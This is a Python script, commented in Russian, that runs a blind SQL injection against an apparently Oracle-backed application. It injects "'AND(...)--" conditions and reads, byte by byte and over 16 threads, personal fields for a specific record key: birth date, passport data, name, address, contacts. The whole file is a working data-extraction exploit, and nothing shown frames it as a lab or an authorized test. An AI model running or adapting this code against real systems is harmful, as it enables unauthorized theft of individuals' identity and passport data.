"""Чтение полей декларации через агрегат MIN: он возвращает ровно одну строку,
поэтому скалярный подзапрос не падает на множественности (ORA-01427).

Цена: агрегат проходит таблицу целиком, поэтому каждый запрос дорогой —
поэтому сначала меряем, отвечает ли приложение на такие запросы вообще
(иначе срабатывает его таймаут), и только потом читаем байты.
"""
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_full as pf  # noqa: E402
from person_row import FREQ as CODES  # noqa: E402

KEY = "CLN='4270138B022PB8'"
FIELDS = ['DROZHD', 'VPASSINF', 'VNAIMP', 'VNAIMF', 'VADRES', 'VKONTAKT', 'DREG']


def payload_len(cond):
    return len(("100682474'AND(%s)--" % cond).encode('utf-8'))


def probe(cond):
    if payload_len(cond) > 100:
        raise ValueError('условие %d B — лимит 100 B' % payload_len(cond))
    return pf.oracle(cond)


def read_bytes(expr, pool, maxpos=60):
    """Байты по позициям: равенство с кодом, коды упорядочены по частоте."""
    def one(pos):
        for code in CODES:
            if probe('ASCII(SUBSTR(%s,%d))=%d' % (expr, pos, code)):
                return code
        return None

    raw = list(pool.map(one, range(1, maxpos + 1)))
    out = bytearray()
    for value in raw:
        if value is None:
            break
        out.append(value)
    return bytes(out).decode('cp1251', 'replace')


def main():
    budget = 150.0
    for i, arg in enumerate(sys.argv):
        if arg == '--budget' and i + 1 < len(sys.argv):
            budget = float(sys.argv[i + 1])
    started = time.time()
    pf.DEADLINE[0] = started + budget
    open(pf.LOGPATH, 'w').close()
    pool = ThreadPoolExecutor(max_workers=16)
    try:
        for col in FIELDS:
            if pf.out_of_time():
                break
            expr = '(SELECT MIN(%s) FROM TNS04001 WHERE %s)' % (col, KEY)
            try:
                alive = probe('%s IS NOT NULL' % expr)
            except Exception as exc:
                pf.log('  %-10s не влезает (%s)' % (col, str(exc)[:40]))
                continue
            if not alive:
                pf.log('  %-10s агрегат не отвечает (таймаут или NULL)' % col)
                continue
            try:
                value = read_bytes(expr, pool)
            except Exception as exc:
                value = '<%s>' % str(exc)[:50]
            pf.log('  %-10s %r' % (col, value))
        pf.log('запросов: %d  время: %.1f s' % (pf.STATS['requests'], time.time() - started))
    finally:
        pool.shutdown(wait=False, cancel_futures=True)


if __name__ == '__main__':
    main()
